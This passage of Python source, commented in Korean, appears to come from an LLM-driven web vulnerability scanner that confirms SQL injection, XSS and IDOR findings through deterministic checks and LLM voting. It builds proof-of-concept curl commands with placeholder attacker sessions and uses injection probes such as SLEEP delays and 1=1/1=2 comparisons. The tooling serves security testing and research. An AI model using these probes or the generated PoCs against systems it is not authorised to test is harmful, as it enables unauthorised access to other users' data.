                      f"재현 페이로드: {demo} — 브라우저 채널 주입 필요(curl 로는 실행 안 됨).")
    return cp


def _attach_xss_poc(findings_x: list, target: Any) -> None:
    """멀티에이전트 XSS executed finding 에 완성형 PoC 를 부착(이미 있으면·탐지기 발견이면 건너뜀).
    탐지기 경로(xss.py)는 생성 시 complete_poc 를 싣지만, scaffold/llm-probe 판정으로 만들어진
    finding 은 안 실어 report 가 빈-param 제네릭 curl(`?entry=`)로 떨어졌다 — 그 갭을 메운다."""
    for f in findings_x:
        if getattr(f, "vuln_type", "") != "xss":
            continue
        if f.signal not in ("executed", "reflected-executed"):   # 파싱-only·near-miss 제외
            continue
        ev = getattr(f, "evidence", None)
        det = getattr(ev, "detail", None)
        if not isinstance(det, dict) or det.get("complete_poc"):  # 탐지기 PoC 보존
            continue
        verdict = det.get("llm_verdict") or {}
        sink = verdict.get("_sink") or verdict.get("observations") or []
        win = next((o.get("prefix") for o in sink if o.get("executed")), None)
        det["complete_poc"] = _xss_complete_poc(target, win)


def _idor_poc_auth_flags(ctx: Any) -> str:
    """공격자 세션을 **플레이스홀더**로 curl 플래그화(실토큰 미노출) — 탐지기(idor.py)와 동형.
    AuthContext.headers 는 bearer({'Authorization': ...}) 또는 쿠키세션({'Cookie': ...})."""
    hd = dict(getattr(ctx, "headers", {}) or {}) if ctx is not None else {}
    if not hd:
        return ""
    parts = []
    for k in hd:
        if k.lower() == "authorization":
            parts.append('-H "Authorization: Bearer <ATTACKER_TOKEN>"')
        elif k.lower() == "cookie":
            parts.append('-b "<ATTACKER_SESSION_COOKIE>"')
        else:
            parts.append(f'-H "{k}: <{k}>"')
    return " " + " ".join(parts)


def _idor_complete_poc(url: str, method: str, ctx: Any, reason: str,
                       forged_field: str = "", returned: str = "",
                       anon: bool = False) -> dict:
    """멀티에이전트 IDOR(_llm_finding) 용 완성형 PoC — 탐지기와 동형(플레이스홀더 세션).
    write(PUT/POST/PATCH/DELETE)면 method·위조 본문을 반영한다(제네릭 PoC 가 method/본문을 무시하고
    GET 으로 떨어지던 버그 방지). anon=True(무단쓰기)면 세션 플래그 없이(미인증 재현)."""
    m = (method or "GET").upper()
    flags = "" if anon else _idor_poc_auth_flags(ctx)
    if m in ("PUT", "POST", "PATCH", "DELETE"):
        import json as _json
        body = _json.dumps({forged_field: "<FORGED_VALUE>"} if forged_field else {},
                           ensure_ascii=False)
        curl = (f'curl -s -X {m}{flags} -H "Content-Type: application/json" '
                f"-d '{body}' \"{url}\"")
        return {"type": "body-idor", "curl": curl, "note": reason}
    cp = {"type": "idor", "curl": f'curl -s{flags} "{url}"', "note": reason}
    if returned:
        cp["returned"] = returned[:200]
    return cp


def _idor_finding(url: str, method: str, param: str, verdict: dict, ctx: Any,
                  reason: str, forged_field: str = "", returned: str = "",
                  anon: bool = False) -> Finding:
    """_llm_finding("idor", ...) + 완성형 PoC 부착(세션·method·위조본문 반영). 멀티에이전트 IDOR
    경로가 complete_poc 없이 제네릭 PoC(세션 없는 GET, write 를 GET 으로)로 떨어지던 갭을 메운다."""
    f = _llm_finding("idor", url, method, param, verdict)
    if isinstance(f.evidence.detail, dict) and not f.evidence.detail.get("complete_poc"):
        f.evidence.detail["complete_poc"] = _idor_complete_poc(
            url, method, ctx, reason, forged_field=forged_field,
            returned=returned, anon=anon)
    return f


def _near_miss_finding(vuln: str, url: str, method: str, param: str,
                       signal: str, reason: str, extra: dict | None = None) -> Finding:
    """확정 못 한 '의심' 입력점 → near-miss Finding(낮은 신뢰도 0.3 = findings(≥0.5) 미만 티어).

    detail['near_miss'] 는 **dict**(summary 포함) — TriageAdvisor 가 nm.get('summary') 로 읽는다.
    extra(_sink·llm_suspect 등)는 detail 최상위에 병합.
    """
    detail: dict = {"near_miss": {"summary": reason}}
    if extra:
        detail.update(extra)
    return Finding(
        vuln_type=vuln,
        location={"url": url, "method": method, "param": param},
        signal=signal, confidence=0.3,
        evidence=Evidence(request=f"{method} {url} [{param}]",
                          response_excerpt=(reason or "")[:300], detail=detail),
        repro_steps=[reason or f"{vuln} 신호 감지했으나 확정 게이트 미통과(검토 필요)"],
    )


def _idor_near_miss(sink: list, url: str, param: str, model: str, verbose: bool) -> Finding | None:
    """atom 이 **확정 못 한** IDOR 교차접근 후보를 LLM 이 '한 번' 판단 → 의심이면 near-miss.

    확정(finding)은 atom 전용(0-FP 유지). LLM 은 여기서 '검토 필요' 플래그만 낸다(확정 아님) —
    정책/관계 의존·가드 불완전처럼 코드가 결정론으로 못 가르는 케이스를 침묵 대신 가시화한다.
    LLM 판정이 불안정(FP/FN)해도 **의심 티어**라 영향이 사람 검토 대상 선별에만 국한된다.
    """
    atk = [o for o in sink if o.get("account") == "attacker" and o.get("status") == 200]
    vic = [o for o in sink if o.get("account") == "victim"]
    if not (atk and vic and abs(atk[-1].get("length", 0) - vic[-1].get("length", 0)) < 120):
        return None                          # 교차접근 후보 자체가 아님 → 의심거리 없음
    card = "\n".join(f"  {o.get('account')}: status={o.get('status')} len={o.get('length')} "
                     f"body={str(o.get('body_excerpt', ''))[:60]!r}"
                     for o in sink if o.get("account"))
    sys_p = ("너는 IDOR 검토자다. 코드가 확정하지 못한 교차접근 후보다. 공격자가 피해자 객체를 "
             "받았고 그게 '권한상 봐선 안 될' 데이터로 보이면 검토 필요다(확정 아닌 '검토 필요' 여부만). "
             "마지막 줄에 정확히 'SUSPECT: yes' 또는 'SUSPECT: no'.")
    try:
        out = _mk_llm(model).generate(f"관측:\n{card}", system=sys_p) or ""
    except Exception:  # noqa: BLE001
        return None
    if re.search(r"SUSPECT:\s*yes", out, re.I):
        reason = "코드 확정 불가(가드 불완전/정책 의존) + LLM 의심 → 수동 검토 권장"
        if verbose:
            print(f"    [near-miss] IDOR 의심(검토 필요): {url} [{param}]")
        return _near_miss_finding("idor", url, "GET", param, "suspected-idor", reason,
                                  {"llm_suspect": True, "_sink": sink})
    return None


def _record_near_miss(vuln: str, v: dict, url: str, method: str, param: str,
                      model: str, verbose: bool) -> None:
    """확정 실패(음성) 케이스 중 **신호는 있던** 것을 near-miss(검토 필요)로 기록. 노이즈 최소화.

    - idor : atom 미확정 교차접근 후보 → LLM 한 번 판단(의심만).
    - xss  : 반사+DOM파싱됐으나 executed 미확인(제한 컨텍스트 등) → 검토 필요.
    - sqli : 수치신호(time/boolean) 감지했으나 재확인 실패(블라인드 가능) → 검토 필요.
    """
    sink = (v or {}).get("_sink") or []
    nm = None
    if vuln == "idor":
        nm = _idor_near_miss(sink, url, param, model, verbose)
    elif vuln == "xss":
        if any(o.get("reflected") and o.get("dom_parsed") and not o.get("executed") for o in sink):
            nm = _near_miss_finding(
                "xss", url, method, param, "reflected-not-executed",
                "반사+DOM파싱됐으나 executed 미확인(제한 컨텍스트 가능) — 검토 필요",
                {"_sink": sink[-4:]})
    elif vuln == "sqli":
        src = (v or {}).get("source", "") or ""
        if "time-reject" in src or "bool-reject" in src:
            nm = _near_miss_finding(
                "sqli", url, method, param, "weak-signal",
                f"수치신호 감지했으나 결정론 재확인 실패({src}) — 블라인드 가능, 검토 필요",
                {"_sink": sink[-6:]})
    if nm is not None:
        _NEAR_MISSES.append(nm)


# 전문가별 허용 signal(enum 제약) — cross-signal 환각(SQLi에 executed 등) 차단.
_ALLOWED_SIGNALS: dict[str, list] = {
    "sqli": ["db_error", "quote-break", "boolean-diff", "time-delay"],
    "xss": ["executed"],
    "idor": ["cross-access"],
}


def _atom_check(vuln: str, sink: list) -> tuple[str, str]:
    """원자 분해 판정(Least-to-Most) — 심볼릭 판단은 코드가 결정론으로. (signal, reason).

    LLM 은 비표준 페이로드를 '탐색'만 하고(창의), 그 관측을 **코드가** 원자 규칙으로 판정(정확).
    논문 근거: 작은 모델은 심볼릭 비교(길이·오류매칭)를 못 함 → 코드로 분해.
    """
    if vuln == "sqli":
        plain = [o for o in sink if o.get("value") is not None
                 and not _SQLI_SPECIAL.search(str(o.get("value")))]
        base_err = plain[0].get("db_error") if plain else None
        base_ms = plain[0].get("elapsed_ms", 0) if plain else 0
        # 원자1: db_error 신규(강신호) — 기준(평범값)과 **다른** 오류가 변형에서 새로 나타남.
        #   단순 '있음'이 아니라 '기준과 다름'으로 비교 → 페이지 텍스트의 ambient DB 단어
        #   (예: 'sqlite' 가 힌트에 박힌 페이지)가 기준에도 매칭돼 생기는 사각을 없앤다.
        #   (기준이 오류 없음이면 base_err=None → 어떤 오류든 신규 = 기존 동작, Juice 무영향.)
        #   단 **기준 프로브 자체가 없으면**(plain=[]) 차등 불가 → db_error 원자 건너뜀
        #   ('base_err=None=오류없음'과 '기준부재'를 구분; ambient 'sqlite' 상존 페이지 FP 차단).
        if plain:
            for o in sink:
                e = o.get("db_error")
                if e and e != base_err and _SQLI_SPECIAL.search(str(o.get("value", ""))):
                    return "db_error", f"db_error={e} (value={o.get('value')!r}, 기준={base_err})"
        # 원자2: 시간기반 — SLEEP(n) 지연이 baseline·SLEEP(0) 대조군보다 충분히 큼(마진 큼)
        hi = [o.get("elapsed_ms", 0) for o in sink if o.get("value")
              and re.search(r"sleep\(\s*[1-9]", str(o["value"]), re.I)]
        lo = [o.get("elapsed_ms", 0) for o in sink if o.get("value")
              and re.search(r"sleep\(\s*0\s*\)", str(o["value"]), re.I)]
        if hi:
            ctrl = min([x for x in (lo + [base_ms]) if x] or [0])
            if max(hi) - ctrl >= 1500 and max(hi) >= 1800:
                return "time-delay", f"SLEEP 지연 {max(hi)}ms vs 대조 {ctrl}ms"
        # 원자3: 불리언 — 참(1=1) vs 거짓(1=2) 길이차 (단 엔드포인트가 '안정'할 때만, 비결정 차단)
        stable = True
        if len(plain) >= 2:
            lim = max(20, int(plain[0].get("length", 1) * 0.05))
            stable = abs(plain[0].get("length", 0) - plain[1].get("length", 0)) <= lim
        if stable:
            t = [o["length"] for o in sink if o.get("value") and "1=1" in str(o["value"])]
            f = [o["length"] for o in sink if o.get("value") and "1=2" in str(o["value"])]
            if t and f and abs(t[0] - f[0]) > 50:
                return "boolean-diff", f"참(1=1) len={t[0]} vs 거짓(1=2) len={f[0]} 차이"
        # 원자4: 문자열 컨텍스트 깨짐 — 비균형 따옴표(홑 ' 또는 겹 ")가 쿼리를 깨 기준과 길이/오류가
        #   크게 달라짐. 에러 텍스트가 눌린 LIKE/문자열 SQLi(예: bWAPP sqli_4)는 db_error·숫자불리언·
        #   문자불리언(뒤 %' 탓 참거짓 동일)이 전부 안 걸려 통째로 놓쳤다. 여기선 어느 컨텍스트가
        #   깨지는지 '후보'만 표시하고, 균형 이스케이프('' 또는 "")로 기준 복구되는지는
        #   _reconfirm_context_break 가 결정론 확정(0-FP). (signal 은 호환상 quote-break 유지.)
        if plain:
            base_len = plain[0].get("length") or 0
            big = max(200, int(base_len * 0.3)) if base_len else 200
            _brk_ctx = {"1'": "홑따옴표", "'": "홑따옴표", "test'": "홑따옴표",
                        "1\"": "겹따옴표", "\"": "겹따옴표", "test\"": "겹따옴표"}
            for o in sink:
                v = str(o.get("value", "")).strip()
                ctx = _brk_ctx.get(v)
                if not ctx:                         # 비균형 따옴표 깨짐 프로브만(숫자/균형 제외)
                    continue
                bl = o.get("length") or 0
                de = o.get("db_error")
                if base_len and abs(base_len - bl) >= big:
                    return "quote-break", f"{ctx} 구조 깨짐 len {base_len}→{bl}"
                if de and de != base_err:
                    return "quote-break", f"{ctx} 신규오류 {de}"
    elif vuln == "xss":
        for o in sink:
            if o.get("executed"):
                return "executed", f"executed=true on prefix={o.get('prefix')!r}"
    elif vuln == "idor":
        atk = [o for o in sink if o.get("account") == "attacker"]
        vic = [o for o in sink if o.get("account") == "victim"]
        anon = [o for o in sink if o.get("account") == "anon"]
        own = [o for o in sink if o.get("account") == "owner"]
        if atk and vic and atk[-1].get("status") == 200 \
                and abs(atk[-1].get("length", 0) - vic[-1].get("length", 0)) < 60:
            # 배제 증거 필수: 교차접근은 '권한없음'을 **배제 추론**으로만 확정할 수 있는데, 그
            # 배제(공개 아님·객체별 응답)는 anon·own 관측이 있어야 평가된다. 가드 계정을 관측 안
            # 했으면 가드가 조용히 스킵돼 공개/공유 리소스를 IDOR 로 오판하므로 → **보수적 미확정**.
            # (고정 배터리는 넷 다 쏘므로 무영향. LLM 주도 프로빙이 가드를 빠뜨릴 때만 작동.)
            if not anon or not own:
                return "", ""
            # 공개 가드: 미인증(anon)도 200+피해자와 유사 → 공개 데이터 → 기각
            if anon[-1].get("status") == 200 \
                    and abs(anon[-1].get("length", 0) - vic[-1].get("length", 0)) < 60:
                return "", ""
            # own_differs: 공격자 자기객체 본문이 피해자객체와 '동일' → 같은/빈 레코드 → 교차 아님
            if own and own[-1].get("status") == 200 \
                    and own[-1].get("body_excerpt", "x") == vic[-1].get("body_excerpt", "y"):
                return "", ""
            return "cross-access", (f"attacker 200, length~victim "
                                    f"({atk[-1].get('length')}~{vic[-1].get('length')}); "
                                    "anon 차단·own 상이")
    return "", ""


# ───────────────────────────────────────────────────────────────────────────
# LLM 검증 실험 — "치트(결정론 atom) 없이 LLM 이 자기 후보를 검증할 수 있는가?"
# 사용자 제기: atom 이 정밀도를 다 하면 '코드가 된다'를 증명할 뿐 'LLM 이 된다'가 아님.
# 판정(generation)과 검증(verification)은 난이도가 다르다(비판<생성) → 검증은 될 수도.
# 같은 관측 sink(증거)를 arm 별 '판정자'에게만 다르게 넘겨 깨끗한 A/B:
#   atom         : 결정론 심볼릭 판정(코드). 0FP 기준점.  [치트]
#   llm          : 7b conclude 그대로 신뢰(나이브). 구 A/B=3~4 FP.
#   llm_verify   : 자기일관성(N회 다수결) + 적대적 검증 에이전트(재프로브·자가반증). [순수 LLM]
#   llm_scaffold : 코드가 심볼릭 비교를 '증거 카드'로 계산, 판정은 LLM. [약한 스캐폴딩]
# ───────────────────────────────────────────────────────────────────────────
# 기본 = llm_scaffold: 코드가 정량 산수(마진·신규성·안정성)만 '증거 카드'로 계산하고
# 최종 판정은 LLM(N=3 자기일관성)이 한다. 3런 반복측정에서 atom(결정론 치트)급 2안정TP·0FP
# 확증(주스숍)·무회귀(Mutillidae). atom 은 이제 선택형 기준점(--judge atom).
_JUDGE_MODE = "llm_scaffold"
_SELF_CONSISTENCY_N = 3
# 적대검증을 쓸 '정성 신호'(코드로 판정 어려운 의미판단 — 공개데이터 여부 등). 정량/이진은 제외.
_QUALITATIVE_SIGNALS = {"cross-access"}
# 연구 토글: 탐지기 '양성'도 LLM 판정층에 재회부할지(기본 False=양성은 결정론 확정).
# True 면 "LLM 이 판정을 어디까지 하나"의 순수형 — 탐지기 TP 를 LLM 이 유지/기각하는지 측정.
_JUDGE_POSITIVES = False
# 연구 토글: 탐지기(결정론)를 아예 건너뛰고 scaffold(증거카드+N=3 투표)만으로 1차 판정할지.
# judge_positives 가 '탐지기 양성을 재판정'이라면, 이건 '탐지기 없이 scaffold 가 곧 탐지기'.
# mt_raw(날것 7b)와 다름 — 코드가 증거카드(정량 산수)는 여전히 계산. SQLi/XSS 만 적용
# (IDOR 는 교차접근=사실 판정이라 scaffold 무의미 → 결정론 유지). 기본 False.
_SCAFFOLD_ONLY = False
# 연구 토글(사용자결정 2026-11-17): llm_scaffold 모드에서 '결정론 atom 게이트'를 먼저 둘지.
# 기본 False = 순수 scaffold — executed/db_error 포함 모든 판정을 N=3 LLM 투표로 넘긴다
# ("결정론 없이 scaffold만으로 되는가" 가설 검증). True 면 atom 이 결정적 신호를 LLM 없이 먼저
# 확정(구 기본, 탐지기급 신뢰도 유지). IDOR 은 무관(항상 atom 고정). 수치 재확인(time/boolean)은
# 투표 경로에서 여전히 코드가 수행("수치비교는 코드").
_ATOM_GATE = False
# LLM-probe 모드(사용자결정 2026-11-18 "결정론 배터리 없이 간다 — 코드 판정 유지"): 고정 프로브
# 배터리(_SEED_PROBES sweep)를 제거하고, LLM 이 sql_probe/xss_probe 로 **프로브 값을 스스로
# 적응 생성**(seed=False)해 sink 를 쌓는다. 판정은 그대로 코드 백스톱(_judge_verdict: db_error
# 신규성·불리언 길이·시간 재확인 + N=3 투표)이 한다("수치비교는 코드"). 시간 무제한 전제라 탐색
# 스텝·시간상한을 넉넉히. 목표=고정 배터리(scaffold-only) 수준의 탐지 리콜을 LLM 주도 프로빙으로 달성.
_LLM_PROBE = False
import os as _os  # 실험용 per-dig 예산 오버라이드(빠른 A/B 용, 기본값은 production 과 동일)
_LLM_PROBE_STEPS = int(_os.environ.get("WVA_PROBE_STEPS", "16"))   # LLM 적응 프로빙 최대 스텝
_LLM_PROBE_TIME_S = int(_os.environ.get("WVA_PROBE_TIME_S", "600"))  # 엔드포인트당 탐색 시간상한

# A(사용자결정 2026-12-15): 에이전트-확정 모드. _dig_expert 루프에 결정론 confirm 툴을 노출해
# 전문가 LLM 이 probe→confirm(ground-truth)→(미확정이면 각도 바꿔 더 프로브)→done 으로 '툴을
# 호출해' 판정을 운전한다. confirm = _judge_verdict(현재 sink): SQLi/XSS=선구제+N=3 투표+후필터,
# IDOR=오라클(가드)+음성 longtail 투표. 최종 emit 게이트도 동일 _judge_verdict 라 0-FP 불변.
# _LLM_PROBE 프로빙(idor seed=True·sqli/xss seed=False) 위에 confirm 툴만 얹는다. 기본 False(현행 불변).
_AGENT_CONFIRM = False
# A-아블레이션(단일 vs 멀티): True 면 orchestrated 디스패치에서 SQLi/XSS 를 역할분담 전문가 2개
# 대신 **제너럴리스트 1개**가 한 세션에서 조사(판정·오라클·recon 은 동일). 멀티에이전트 역할분담이
# 약한 모델에 주는 이점을 분리 측정. 기본 off=현행 불변. (classic for-loop 경로엔 미적용=orchestrated 전용.)
_SINGLE_AGENT = False
# A-아블레이션 대칭성(SQLi-bias caveat 해소): 제너럴리스트의 전담 궤적을 어느 클래스에 앵커링하는가.
# "sqli"(기본, 현행)=SQLi dig 하네스로 탐색→XSS 는 그 sink 를 판정. "xss"=거울상(XSS dig→SQLi 판정).
# 판정자 _judge_verdict 는 SQLi 엔 능동 재프로브 floor(_reconfirm_context_break·_boolean_pair_rescue)가
# 있어 앵커와 무관하게 확정되지만, XSS 는 능동 floor 가 없어 '에이전트가 sink 에 executed 를 넣었는가'에
# 의존한다 → lead 를 뒤집어 floor 없는 클래스(XSS)를 전담 궤적에 앉히면 리콜 손실이 harness 편향인지
# 역할분담 본질인지 분리 측정된다. 기본 "sqli"=현행 불변.
_SINGLE_AGENT_LEAD = "sqli"

# near-miss(의심) 티어: 코드가 '확정'은 못 했으나 신호는 있던 입력점을 모은다(확정=findings 와 격리).
# 0-FP 는 findings 쪽이 결정론 전용이라 보존하고, 여기에 '검토 필요'를 쌓아 FN 을 침묵 대신 가시화.
# IDOR 은 atom 이 확정 못 한 교차접근 후보를 LLM 이 '한 번 판단'(의심만, 확정 아님)해 여기로 올린다.
_NEAR_MISSES: list = []


def get_last_near_misses() -> list:
    """직전 run_multiagent_scan 이 모은 near-miss(의심·검토 필요) Finding 목록."""
    return list(_NEAR_MISSES)


def set_judge_mode(mode: str, judge_positives: bool = False,
                   scaffold_only: bool = False, atom_gate: bool = False,
                   llm_probe: bool = False, agent_confirm: bool = False,
                   single_agent: bool = False, single_agent_lead: str = "sqli") -> None:
    """판정층 arm 설정(연구 토글). run_multiagent_scan 가 스캔 시작 시 호출."""
    global _JUDGE_MODE, _JUDGE_POSITIVES, _SCAFFOLD_ONLY, _ATOM_GATE, _LLM_PROBE, _AGENT_CONFIRM
    global _SINGLE_AGENT, _SINGLE_AGENT_LEAD
    _JUDGE_MODE = (mode or "llm_scaffold").strip()
    _JUDGE_POSITIVES = bool(judge_positives)
    _SCAFFOLD_ONLY = bool(scaffold_only)
    _ATOM_GATE = bool(atom_gate)
    _LLM_PROBE = bool(llm_probe)
    _AGENT_CONFIRM = bool(agent_confirm)
    _SINGLE_AGENT = bool(single_agent)            # A-아블레이션: 단일 제너럴리스트 디스패치
    _SINGLE_AGENT_LEAD = single_agent_lead if single_agent_lead in ("sqli", "xss") else "sqli"
    _FLOW_CONFIRM["calls"] = 0                    # step-2: 흐름 verdict 게이트 회계 스캔마다 리셋


def set_self_consistency_n(n: int | None) -> None:
    """자기일관성 투표 샘플 수 N 설정(ablation E2/재현용). None·비정상이면 기존값 유지.

    모듈 전역이라 비(非)orchestrated·orchestrated 양 경로의 판정(_llm_vote)이 동일하게 읽는다.
    run_multiagent_scan 이 스캔 시작 시(orchestrated 위임 전에) 호출 → 두 경로 모두 적용."""
    global _SELF_CONSISTENCY_N
    if n is not None and int(n) >= 1:
        _SELF_CONSISTENCY_N = int(n)


def _llm_rejudge_positive(vuln: str, raw_reg: ToolRegistry, model: str, verbose: bool,
                          default_on_empty: bool = True) -> dict:
    """seed 프로브로 '표준 배터리' sink 를 구성(탐지기가 쓴 것과 같은 증거) → _judge_verdict(기본 scaffold).

    두 용도:
      - judge_positives(default_on_empty=True): 탐지기 '양성'을 재회부. 증거 수집 실패 시
        **양성 유지**(파괴 금지 — 측정은 'LLM 이 기각했나'지 '증거 못 모았나'가 아님).
      - scaffold_only(default_on_empty=False): 탐지기 없이 scaffold 가 1차 판정. 증거 없으면 **아님**."""
    sink: list = []
    restore: list = []
    for _name, _tool in list(raw_reg._tools.items()):
        _orig = _tool.fn
        restore.append((_tool, _orig))

        def _w(*a, _orig=_orig, _name=_name, **k):
            r = _orig(*a, **k)
            if isinstance(r, dict) and "error" not in r:
                sink.append({"tool": _name, **r})
            return r

        _tool.fn = _w
    try:
        for _tn, _ta in _SEED_PROBES.get(vuln, []):
            try:
                raw_reg.call(_tn, _ta)
            except Exception:  # noqa: BLE001
                pass
    finally:
        for _tool, _orig in restore:
            _tool.fn = _orig
    if not sink:
        if default_on_empty:
            return {"vulnerable": True, "signal": "", "reason": "재판정 증거 수집 실패 → 양성 유지",
                    "source": "llm-positive(no-evidence)", "_sink": []}
        return {"vulnerable": False, "signal": "", "reason": "증거 수집 실패 → 아님",
                "source": "scaffold-only(no-evidence)", "_sink": []}
    jv = _judge_verdict(vuln, sink, raw_reg, model, {}, verbose)
    jv["_sink"] = sink
    return jv


_JUDGE_SYS: dict[str, str] = {
    "sqli": (
        "너는 SQL Injection 판정관이다. 아래는 한 입력 지점에 보낸 프로브별 응답 관측이다.\n"
        "진짜 SQLi 의 신호(하나라도 명확하면 vulnerable=true):\n"
        "- db_error: 특수문자 없는 기준값(예: value='1')에는 db_error 가 없는데 어떤 변형 "
        "value 에서 db_error 가 **새로** 나타남.\n"
        "- boolean-diff: 참(1=1) 응답 length 와 거짓(1=2) 응답 length 가 크게(>50) 다름. "
        "단 기준값끼리 length 가 거의 같아야(엔드포인트 안정) 유효 — 들쭉날쭉하면 근거 아님.\n"
        "- time-delay: SLEEP(2)/pg_sleep(2) 류 elapsed_ms 가 대조군(SLEEP(0)·기준값)보다 "
        "약 1500ms 이상 큼.\n"
        "숫자 비교만으로 판정하라. '그럴듯함'·텍스트 인상으로 판정 금지. 신호가 애매하면 false."
    ),
    "xss": (
        "너는 XSS 판정관이다. 아래는 접두(prefix)별 반영/실행 관측이다.\n"
        "**executed=true 인 prefix 가 하나라도 있어야만** vulnerable=true(signal=executed). "
        "reflected 나 dom_parsed 만으로는 취약 아님(실행 증거 필요). 없으면 false."
    ),
    "idor": (
        "너는 IDOR(접근통제) 판정관이다. 아래는 같은 피해자 객체를 여러 계정으로 요청한 관측이다.\n"
        "주의: 'attacker 와 victim 의 status·length 가 같다'는 것 **자체는 취약 근거가 아니다** "
        "— 진짜 IDOR·공개데이터·공통에러 모두 '같게' 보인다. 반드시 아래 가드부터 확인하라.\n"
        "**기각 가드(순서대로 확인; 하나라도 걸리면 즉시 vulnerable=false, 유사성 무시):**\n"
        "1. attacker status 가 **정확히 200 이 아니면**(401·403·404·500·에러 포함) → false "
        "(200 아니면 데이터 획득 자체가 없음; 500 은 공통 에러라 '같아' 보일 뿐).\n"
        "2. anon(미인증)도 status 200 이고 length 가 victim 과 유사하면 → **공개 데이터** → false.\n"
        "3. owner(공격자 자기객체) body 가 victim body 와 동일하면 → 같은/빈 레코드 → false.\n"
        "위 1·2·3 을 **모두 통과**하고 attacker status=200 이며 length 가 victim 과 거의 같을 때만 "
        "vulnerable=true(signal=cross-access). 증거카드에 '기각 쪽'이 표시되면 그대로 false. "
        "인상·유사성으로 판정 금지 — 가드 숫자 비교만으로 판정하라."
    ),
}


def _render_sink(vuln: str, sink: list) -> str:
    """관측 sink 전체(잘림 없이)를 LLM 판정용으로 구조화 렌더."""
    lines = []
    for i, o in enumerate(sink):
        if vuln == "sqli":
            lines.append(f"[{i}] value={o.get('value')!r} status={o.get('status')} "
                         f"length={o.get('length')} db_error={o.get('db_error')!r} "
                         f"elapsed_ms={o.get('elapsed_ms')}")
        elif vuln == "xss":
            lines.append(f"[{i}] prefix={o.get('prefix')!r} reflected={o.get('reflected')} "
                         f"dom_parsed={o.get('dom_parsed')} executed={o.get('executed')}")
        elif vuln == "idor":
            lines.append(f"[{i}] account={o.get('account')} status={o.get('status')} "
                         f"length={o.get('length')} "
                         f"body_excerpt={str(o.get('body_excerpt',''))[:80]!r}")
    return "\n".join(lines) if lines else "(관측 없음)"


def _parse_verdict_json(text: str) -> dict:
    """LLM 출력에서 {\"vulnerable\":..} JSON 객체 하나를 관대하게 추출."""
    dec = json.JSONDecoder()
    i, n = 0, len(text)
    while i < n:
        if text[i] == "{":
            try:
                obj, _end = dec.raw_decode(text, i)
            except json.JSONDecodeError:
                i += 1
                continue
            if isinstance(obj, dict) and "vulnerable" in obj:
                return obj
            i = _end
            continue
        i += 1
    low = text.lower()
    return {"vulnerable": "true" in low and "false" not in low}


def _llm_judge_once(vuln: str, rendered: str, model: str, card: str = "", seed: int = 0) -> dict:
    """7b 가 렌더된 관측(+선택적 증거카드)을 보고 단발 판정 → {vulnerable,signal,reason}."""
    allowed = _ALLOWED_SIGNALS.get(vuln, [])
    sysmsg = _JUDGE_SYS[vuln] + (
        f'\n\n허용 signal: {allowed}. 반드시 JSON 객체 **하나만** 출력:\n'
        '{"vulnerable": true, "signal": "<허용 중 하나 또는 빈 문자열>", "reason": "<한 줄 근거>"}')
    user = (f"[코드가 계산한 증거 카드]\n{card}\n\n" if card else "") + f"[관측]\n{rendered}"
    try:
        out = _mk_llm(model, seed_offset=seed).generate(user, system=sysmsg)
    except Exception as exc:  # noqa: BLE001
        return {"vulnerable": False, "signal": "", "reason": f"judge오류:{str(exc)[:60]}"}
    v = _parse_verdict_json(out)
    sig = str(v.get("signal") or "")
    if sig not in allowed:
        sig = allowed[0] if (v.get("vulnerable") and allowed) else ""
    return {"vulnerable": bool(v.get("vulnerable")), "signal": sig,
            "reason": str(v.get("reason") or "")[:200]}


def _llm_vote(vuln: str, sink: list, model: str, n: int, verbose: bool,
              card: str = "") -> dict:
    """자기일관성: N회 판정 과반 다수결. 각 표는 서로 다른 고정 seed(재현가능한 다양성, temperature 고정)."""
    rendered = _render_sink(vuln, sink)
    votes = [_llm_judge_once(vuln, rendered, model, card=card, seed=i) for i in range(max(1, n))]
    yes = [v for v in votes if v["vulnerable"]]
    vulnerable = len(yes) * 2 > len(votes)              # 과반
    if vulnerable:
        common = Counter(v["signal"] for v in yes if v["signal"]).most_common(1)
        signal = common[0][0] if common else (_ALLOWED_SIGNALS.get(vuln, [""]) or [""])[0]
        reason = next((v["reason"] for v in yes if v["signal"] == signal), yes[0]["reason"])
    else:
        signal, reason = "", ""
    if verbose:
        print(f"    [자기일관성] {len(yes)}/{len(votes)} 취약 → "
              f"{'취약' if vulnerable else '아님'}{(' ('+signal+')') if signal else ''}")
    return {"vulnerable": vulnerable, "signal": signal, "reason": reason,
            "votes": f"{len(yes)}/{len(votes)}"}


_ADVERSARIAL_SYS = (
    "너는 회의적 검증관이다. 다른 에이전트가 이 지점을 '{vuln} 취약(signal={signal})'이라 주장했다. "
    "네 임무는 그 주장을 **반증**하는 것 — 양성처럼 보이는 '무해한 설명'을 찾아라:\n"
    "- (XSS) 반영은 됐지만 실제 실행은 안 됨\n"
    "- (IDOR) 공개 데이터라 미인증도 접근 가능 / 같은·빈 레코드\n"
    "- (SQLi) 엔드포인트가 원래 불안정해 길이가 들쭉날쭉 / 오류가 입력과 무관하게 상존\n"
    "제공된 도구로 **직접 다시 프로브**해 확인한 뒤, rebut(refuted, reason) 을 한 번만 호출하라. "
    "refuted=true = 무해함을 입증(반증 성공), refuted=false = 반증 실패(취약 주장 유지)."
)


def _llm_adversarial(vuln: str, signal: str, raw_reg: ToolRegistry,
                     model: str, verbose: bool) -> tuple[bool, str]:
    """적대적 검증(순수 LLM): 재프로브 후 자가반증. 반환 (upheld, reason)."""
    result = {"refuted": False, "reason": ""}
    raw_reg._tools.pop("conclude", None)                # 검증 단계엔 conclude 제거(rebut 만)

    @raw_reg.register(
        name="rebut",
        description="반증 결론을 한 번 남겨라(그 뒤 종료).",
        parameters={"type": "object", "properties": {
            "refuted": {"type": "boolean"},
            "reason": {"type": "string"}},
            "required": ["refuted"]},
    )
    def rebut(refuted: Any, reason: str = "") -> dict:
        result.update(refuted=bool(refuted), reason=str(reason or ""))
        return {"recorded": True}

    sysmsg = _ADVERSARIAL_SYS.format(vuln=vuln, signal=signal or "?")
    agent = Agent(_mk_llm(model), raw_reg, system_prompt=sysmsg,
                  max_steps=5, time_limit_s=100, verbose=False)
    try:
        agent.run(f"이 '{vuln}({signal})' 주장을 반증하라. 도구로 재프로브한 뒤 rebut 을 호출.")
    except Exception as exc:  # noqa: BLE001
        if verbose:
            print(f"    [적대검증 중단] {str(exc)[:60]}")
    if verbose:
        print(f"    [적대검증] {'반증성공→기각' if result['refuted'] else '반증실패→유지'}")
    return (not result["refuted"], result["reason"])    # upheld = 반증 실패


def _evidence_card(vuln: str, sink: list) -> str:
